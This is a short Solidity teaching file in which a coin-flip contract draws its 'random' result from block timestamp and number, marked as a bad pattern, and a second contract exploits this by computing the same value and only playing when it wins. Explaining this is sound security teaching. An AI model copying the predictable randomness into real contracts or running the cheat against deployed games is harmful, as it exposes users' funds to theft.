// SPDX-License-Identifier: MIT
pragma solidity ^0.9.0;

// BAD: everything a contract can read is public, so the "random" number can be computed in advance.
contract CoinFlip {
    uint256 public wins;

    function flip(bool guess) external returns (bool won) {
        bool coin = uint256(keccak256(abi.encodePacked(block.timestamp, block.number))) % 2 == 0;
        won = (guess == coin);
        if (won) wins++;
    }
}

// The attacker computes the same "random" coin in the same transaction, and only plays when it wins.
contract CoinFlipCheat {
    function cheat(CoinFlip game) external {
        bool coin = uint256(keccak256(abi.encodePacked(block.timestamp, block.number))) % 2 == 0;
        require(game.flip(coin), "would lose");
    }
}
